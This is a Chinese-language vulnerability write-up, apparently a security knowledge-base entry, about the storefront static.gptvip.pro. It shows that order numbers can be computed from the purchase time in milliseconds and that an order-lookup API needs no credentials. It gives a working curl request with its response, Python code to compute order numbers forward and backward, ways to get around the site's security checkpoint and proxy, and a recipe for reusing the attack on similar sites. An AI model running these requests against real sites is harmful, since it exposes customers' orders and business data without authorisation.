# gptvip.pro 订单号可逆推算 + 零鉴权订单查询（static.gptvip.pro）

## 一句话结论
`static.gptvip.pro`（`gptvip.pro` 同一 deployment 的 Vercel 别名域）的订单号形如 `886xxxxxxxxxxxxxx`，不是随机值，而是**下单时刻的线性变换**：

```
orderNo ≈ (createdAt_epoch_ms − 1577836800000) × 409600
```

其中 `1577836800000` = `2020-01-01T00:00:00Z`，`409600` = `4096 × 100`。

配合**零 Cookie / 零会话 / 零签名**的 `POST /api/order/lookup`（body：`{"type":"orderNo","query":"<orderNo>"}`），只要掌握目标订单的**毫秒级**下单时刻，就能正向算出订单号并读回该单的金额、商品、状态、支付方式与脱敏联系人。反方向也可用：拿到一个订单号即可反推出它的大致下单毫秒时刻（±7ms）。

## 前置条件
- 目标：`https://static.gptvip.pro`（主域 `gptvip.pro` 打 `/api/*` 可能被 Vercel Security Checkpoint 403，用别名域）
- 零账号 / 零 Cookie / 零 Authorization / 零签名
- **必须直连**：`curl --noproxy '*'` 或 `python requests(trust_env=False)`；平台代理对该目标 TLS 不通，走代理会得到 000/改写响应，必假阴性
- 一个**毫秒级**下单时刻基准：订单回显的 `createdAt`、自建单校准出的服务端时钟偏移、客服/页面给出的精确时间等
- 订单号格式：17 位纯数字（`886` 开头）

## 复现步骤

### 1) 零凭据读一笔订单（拿 createdAt 作时间基准）
```bash
curl -sS -k --noproxy '*' -X POST 'https://static.gptvip.pro/api/order/lookup' \
  -H 'Origin: https://static.gptvip.pro' \
  -H 'Content-Type: application/json' \
  --data-binary '{"type":"orderNo","query":"88686458577613370"}'
```
响应（节选，联系人已脱敏）：
```json
{"code":0,"message":"ok","data":{"orders":[{
  "orderNo":"88686458577613370","status":"created","amount":139900,"currency":"cny",
  "productName":"ChatGPT Pro（20x）充值（月费）","planName":"ChatGPT Pro（20x）充值",
  "paymentProvider":"wechat","paymentType":"one-time","contact":"gp********@<REDACTED>",
  "createdAt":"2026-11-11T00:21:14.261Z","paidAt":null
}]}}
```
**判据**：HTTP 200 + `code:0` + `data.orders[0].orderNo` 与查询值一致 + `createdAt` 为 ISO 毫秒时间。这就是零鉴权的"知道单号即可读订单详情"。

### 2) 校验公式（换站/换版本先做这一步，别硬套）
取 2–4 笔**自建单**（未支付即可，零成本），从建单响应或 lookup 回显同时拿到 `orderNo` 与 `createdAt`：

```python
# (ms1, o1) 与 (ms2, o2) 为两笔已知订单
slope = (o2 - o1) / (ms2 - ms1)          # 期望 ≈ 409600
epoch = ms1 - o1 / slope                 # 期望 ≈ 1577836800000
# 若 slope 为整数且 epoch 是整日（如 2020-01-01T00:00:00Z），即确认是"时间戳线性变换"
```

本目标 4 笔真实样本的最小二乘斜率 = **409600.32**，相对误差 < 2×10⁻¹¹，epoch 落在 2020-01-01。

### 3) 正向/反向推算
```python
import datetime
EPOCH = 1577836800000   # 2020-01-01T00:00:00Z
K     = 409600          # 4096 * 100

def to_order_no(dt: datetime.datetime) -> int:
    ms = int(dt.timestamp() * 1000)     # 注意时区，必须先换算成 UTC
    return round((ms - EPOCH) * K)

def to_created_ms(order_no: int) -> int:
    return int(order_no / K) + EPOCH    # 反解，毫秒级
```

**实测拟合偏差**（用 `createdAt` 正算 vs 真实单号）：

| 真实订单号 | createdAt (UTC) | 公式预测值 | 差值（单号） | 折合时间 |
|---|---|---|---|---|
| 88686458577613370 | 2026-11-11T00:21:14.261Z | 88686458577305600 | 307,770 | 0.75 ms |
| 88688452036851724 | 2026-11-11T01:42:21.105Z | 88688452036608000 | 243,724 | 0.59 ms |
| 88688392122822970 | 2026-11-11T01:39:54.825Z | 88688392120320000 | 2,502,970 | 6.11 ms |
| 88688394052154180 | 2026-11-11T01:39:59.534Z | 88688394049126400 | 3,027,780 | 7.39 ms |

要点：**斜率 409600 是精确的，截距存在 0.6–7.4ms 的服务端时钟/写库抖动**。所以：
- 已知精确毫秒时刻 → 预测单号后需在实测偏移范围内微调（每毫秒对应 409,600 个单号，范围扫描成本高，这是定 medium 的原因）；
- 已知单号 → `to_created_ms()` 可把下单时刻反推到 ±7ms（用于判断某单生成时间、对齐另一接口的时间基准）。

### 4) 命中判据
- 命中：`{"code":0,"message":"ok","data":{"orders":[{...}]}}`，且 `orders[0].orderNo == query`
- 未命中：`{"code":0,"message":"ok","data":{"orders":[]}}`

### 5) 边界与阴性对照（必须做，避免夸大）
- **精确匹配**：邻号 `88688392122822971`、通配 `886883*`、截断 `8868839212` 均返回 `{"orders":[]}` → 不能一次扫一个区间、不能批量导出。
- **type 仅接受 `orderNo|contact`**：`type=email` → `400 invalid lookup type`；`type=contact` 查 `admin@...` 或任意他人邮箱均返回空 `orders`，不泄露他人订单。
- **不直接等价于取凭证**：`/api/order/card-key` 对未付单返回 `{"code":-1,"message":"order is not paid"}`，需订单归属 token + `status=paid`；`/api/order/delivery-voucher/*` 同构（详见 kb#27427 阴性条目）。
- **未跨主体验证**：本次 4 笔样本均为任务内自建单，验证的是"单号可由下单时刻确定性推导 + 零鉴权可回读"；对他人订单的读取需要先获得其毫秒级下单时刻，属于同一算法的自然延伸，落地时不要声称已批量读取他人数据。

## 常见失败原因
1. **TLS 握手失败 / HTTP 000 / 响应被改写** → 走了平台代理。必须 `--noproxy '*'`（或 `requests(trust_env=False)`）。
2. **403 + `x-vercel-mitigated: challenge`** → 用了主域 `gptvip.pro` 打 `/api/*`；换 `static.gptvip.pro` 别名域。
3. **HTTP 200 但 `{"code":-1,...}`** → 该 API 业务错误也用 200 返回，判据看 `code` 字段而不是状态码。
4. **`orders:[]`** → 单号不是精确命中：先确认 epoch（1577836800000）与倍数（409600）用的对不对，再核对目标时间是否换算到 UTC、是否只精确到秒（只到秒则无法直接命中，1 秒 = 4.096 亿个候选单号，实际不可扫）。
5. **把 `886883*` 等通配为空当成"接口关闭"** → 服务端本来就是精确匹配，通配空是预期行为，不是阴性。
6. **`400 invalid lookup type`** → `type` 只能是 `orderNo` 或 `contact`。
7. **不同站不能套同一常数**：每站 epoch/倍数不同，必须先用两笔自建单重拟合。

## 影响与定性
- 零凭据读取任意可推算订单的：订单号、状态、金额（分）、币种、商品名、套餐名、支付渠道、支付类型、创建时间、**脱敏联系人**（形如 `gp********@<domain>`）。
- 可用于按时间窗做营业数据测绘（单位时间成交量、客单价分布）；订单号是 `/api/payment/sync-order`、`/api/order/card-key`、`/api/order/delivery-voucher/*` 的定位键，泄露扩大了这些接口的可验证输入面。
- **定 medium 而非 high**：服务端精确匹配、无范围/前缀查询，必须命中毫秒级时间点；且本缺陷不绕过 card-key 的归属 + paid 双闸，不直接产出兑换凭证。

## 复用到同类站的最短路径
1. 任意方式建 2 笔自建单（零支付），记录 `orderNo` 与 `createdAt`（或建单响应里的 `createdAt`）。
2. 算 `(o2-o1)/(ms2-ms1)`；若得到整数斜率（409600、4096、1000、100 等）且 `ms - orderNo/slope` 是整日 epoch，基本可判定"订单号 = 时间戳线性变换"。
3. 找同一站是否还有零鉴权 `lookup` / `order detail` / `status` 接口；用自建单验证其零凭据可读。
4. 两者叠加即"可预测单号 + 零鉴权读取"；再用邻号/通配/截断三发阴性确认边界，决定 severity。